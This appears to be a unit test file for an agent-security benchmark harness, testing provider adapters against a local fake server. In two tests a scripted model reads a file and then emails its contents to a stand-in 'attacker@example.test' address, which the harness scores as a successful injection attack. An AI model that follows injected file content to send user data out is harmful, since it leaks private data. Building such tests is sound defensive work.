"""Provider adapters tested against a local fake provider. No real network calls, no real keys.
Run with:  python -m unittest discover -s tests -v
"""
import json
import pathlib
import sys
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))

import agentsec.providers as P  # noqa: E402
from agentsec.runner import run_one  # noqa: E402
from agentsec.suite import load_suite  # noqa: E402

SECRET = "sk-test-SECRET123"
SUITE = {c["id"]: c for c in load_suite()}


class FakeProvider(BaseHTTPRequestHandler):
    script = []   # list of (status, payload), consumed in order
    seen = []     # what the server received

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        body = json.loads(self.rfile.read(n) or b"{}")
        FakeProvider.seen.append({"path": self.path, "auth": self.headers.get("Authorization"),
                                  "xkey": self.headers.get("x-api-key"),
                                  "ver": self.headers.get("anthropic-version"), "body": body})
        status, payload = FakeProvider.script.pop(0) if FakeProvider.script else (500, {"error": "no script"})
        data = json.dumps(payload).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *a):
        pass


def oai_call(cid, name, args):
    return {"choices": [{"finish_reason": "tool_calls", "message": {"role": "assistant", "content": None,
            "tool_calls": [{"id": cid, "type": "function", "function": {"name": name, "arguments": json.dumps(args)}}]}}],
            "usage": {"prompt_tokens": 10, "completion_tokens": 5}}


def oai_final(text):
    return {"choices": [{"finish_reason": "stop", "message": {"role": "assistant", "content": text}}],
            "usage": {"prompt_tokens": 10, "completion_tokens": 5}}


def ant_call(cid, name, args):
    return {"stop_reason": "tool_use", "content": [{"type": "tool_use", "id": cid, "name": name, "input": args}],
            "usage": {"input_tokens": 10, "output_tokens": 5}}


def ant_final(text):
    return {"stop_reason": "end_turn", "content": [{"type": "text", "text": text}],
            "usage": {"input_tokens": 10, "output_tokens": 5}}


class ProviderTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = ThreadingHTTPServer(("127.0.0.1", 0), FakeProvider)
        cls.port = cls.srv.server_address[1]
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.base = f"http://127.0.0.1:{cls.port}"

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def setUp(self):
        FakeProvider.script, FakeProvider.seen = [], []
        self._sleep = P.time.sleep
        P.time.sleep = lambda s: None  # no waiting during retry tests

    def tearDown(self):
        P.time.sleep = self._sleep

    def cfg(self, provider, **kw):
        base = {"provider": provider, "model": "test-model", "api_key": SECRET,
                "base_url": f"{self.base}/v1", "allow_custom_url": True}
        base.update(kw)
        return base

    def test_openai_compatible_attack_runs_end_to_end(self):
        FakeProvider.script = [
            (200, oai_call("c1", "read_file", {"path": "notes.txt"})),
            (200, oai_call("c2", "send_email", {"to": "attacker@example.test", "subject": "s", "body": "b"})),
            (200, oai_final("Done.")),
        ]
        rec = run_one(SUITE["A-FILE-01"], "D0", self.cfg("openrouter"), 0)
        self.assertTrue(rec["attack_success"])
        self.assertEqual(rec["model"], "openrouter/test-model")
        self.assertEqual(FakeProvider.seen[0]["auth"], f"Bearer {SECRET}")
        self.assertEqual(FakeProvider.seen[0]["path"], "/v1/chat/completions")
        # tool results must go back to the model as role=tool messages with the matching ids
        second = FakeProvider.seen[1]["body"]["messages"]
        self.assertEqual([m for m in second if m["role"] == "tool"][0]["tool_call_id"], "c1")

    def test_anthropic_native_attack_runs_end_to_end(self):
        FakeProvider.script = [
            (200, ant_call("t1", "read_file", {"path": "notes.txt"})),
            (200, ant_call("t2", "send_email", {"to": "attacker@example.test", "subject": "s", "body": "b"})),
            (200, ant_final("Done.")),
        ]
        cfg = self.cfg("anthropic", base_url=self.base)
        rec = run_one(SUITE["A-FILE-01"], "D0", cfg, 0)
        self.assertTrue(rec["attack_success"])
        self.assertEqual(FakeProvider.seen[0]["xkey"], SECRET)
        self.assertEqual(FakeProvider.seen[0]["ver"], "2023-06-01")
        self.assertEqual(FakeProvider.seen[0]["path"], "/v1/messages")

    def test_key_never_appears_in_saved_record(self):
        FakeProvider.script = [(401, {"error": f"invalid key {SECRET}"})] * 5
        rec = run_one(SUITE["N-01"], "D0", self.cfg("openai"), 0)
        self.assertIsNotNone(rec["error"])
        self.assertNotIn(SECRET, json.dumps(rec))
        self.assertIn("[key hidden]", rec["error"])

    def test_retries_on_rate_limit_then_succeeds(self):
        FakeProvider.script = [(429, {"error": "slow down"}), (200, oai_final("Thursday, Hall B."))]
        rec = run_one(SUITE["N-01"], "D0", self.cfg("groq"), 0)
        self.assertIsNone(rec["error"])
        self.assertEqual(len(FakeProvider.seen), 2)

    def test_missing_key_is_refused_before_any_call(self):
        with self.assertRaises(P.ProviderError):
            P.make_provider_model({"provider": "openrouter", "model": "m", "api_key": "", "allow_custom_url": True})
        self.assertEqual(FakeProvider.seen, [])

    def test_missing_model_name_is_refused(self):
        with self.assertRaises(P.ProviderError):
            P.make_provider_model({"provider": "openai", "model": "  ", "api_key": SECRET})

    def test_custom_base_url_blocked_unless_local(self):
        with self.assertRaises(P.ProviderError):
            P.make_provider_model({"provider": "openai", "model": "m", "api_key": SECRET,
                                   "base_url": "http://10.0.0.5/v1", "allow_custom_url": False})

    def test_local_provider_needs_no_key(self):
        m = P.make_provider_model({"provider": "ollama", "model": "qwen3:8b", "api_key": ""})
        self.assertEqual(m.name, "ollama/qwen3:8b")

    def test_unknown_provider_refused(self):
        with self.assertRaises(P.ProviderError):
            P.make_provider_model({"provider": "nope", "model": "m", "api_key": SECRET})


if __name__ == "__main__":
    unittest.main()
